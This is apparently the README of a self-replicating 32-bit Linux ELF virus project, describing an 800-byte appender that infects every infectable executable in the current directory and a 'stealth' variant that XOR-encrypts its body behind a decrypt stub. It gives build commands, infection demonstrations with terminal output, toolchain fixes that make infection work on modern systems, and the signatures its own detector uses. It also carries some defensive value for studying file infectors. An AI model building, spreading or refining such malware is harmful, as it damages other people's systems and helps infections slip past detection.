ELF x86 appender virus in 800b
===============================
The virus infects every infectable elf executable in the current directory using [Silvio's](https://en.wikipedia.org/wiki/Silvio_Cesare) classic .text section padding technique. Without debugging symbols it comes in at 800b

* mmap host for improved efficiency 
* virus length using jmp trick so no bootstrapping
* overwrites ELF header entry point
* 32bit only

Compile
-------

The virus runs in docker although you do not have to use docker. `./build.sh` builds the image (pinned to `linux/amd64` so it also works on Apple Silicon) and `./docker.sh` shells into it with `src` mounted at `/virus`. `src/appender` and `src/stealth` each have a Makefile: `cd /virus/appender && make` (or `/virus/stealth`) to compile. The virus and host end up in `/tmp`.

```
18:57 $ ./docker.sh

root@5d3f53a66f94:/# cd /virus/appender/
root@5d3f53a66f94:/virus/appender# make
root@5d3f53a66f94:/virus/appender# cd /tmp/

root@5d3f53a66f94:/tmp# ./info.sh host
**** host ****
cb261f205ba23d2fcc49fecbcd91e072  host
entry point address:              0x8048320
host is clean

root@203ff78bcad2:/tmp# ./appender
infect
root@203ff78bcad2:/tmp# ./host
infect
hello world

root@5d3f53a66f94:/tmp# ./info.sh host
**** host ****
72f68dd92d78201725a85b4b00254848  host
entry point address:              0x80485bd
host is infected
```

Notes
-----

* The Makefile uses `gcc -m32 -no-pie`: modern gcc defaults to PIE and the virus only infects `ET_EXEC` executables
* The file size is read at offset 44 of the i386 stat struct (offset 20 is `st_nlink`, which used to break the scan)
* `find_tphdr` accepts any `p_offset`: modern linkers page-align the text segment at `0x1000` instead of `0`
* The `infect` banner is written to fd 0, so it only shows up on a tty — use `./docker.sh` (`-i -t`)

Stealth
-------

`stealth.s` is the same appender with an encrypted payload. The padding of each infected host holds `[decrypt stub][XOR'd body]` and `e_entry` points at the stub, which copy-decrypts the body into a fresh anonymous RWX buffer at run time. It cannot decrypt in place: the padding lives in the host's read-only text segment, and the mapping is file-backed, so dirty pages would be written back and the file would silently decrypt itself on disk. The buffer also gets a plaintext copy of the stub, so a heap-resident copy can keep planting it into further victims.

The exit patch (`bd <host entry> ff e5`) is applied *before* encryption — the appender scans its own plaintext body for the patch point and writes the patched bytes into the ciphertext — so the stub stays dumb: mmap, XOR, jump. The key is `time() ^ mmap address`, stored in a one-byte slot the appender fills when it plants the stub.

The detector grew a second signature to keep up: the stub's `mmap2` setup (`mov $7` / `mov $34` / `mov $-1` / `int $0x80`). Those instructions are fixed across builds — only the length immediates vary and they fall outside the window. A stealth-infected host reads as `infected (stealth)`; the plaintext appender carries both the stub and the unencrypted body, so its signature wins outright and reads as `infected (appender)`.

```
root@5d3f53a66f94:/tmp# ./stealth
infect
root@5d3f53a66f94:/tmp# ./host
infect
hello world
root@5d3f53a66f94:/tmp# ./info.sh host
**** host ****
f5dabcc84a1ac62fc1a7dec0abe88bcd  host
entry point address:              0x80491bc
host is infected (stealth)
```
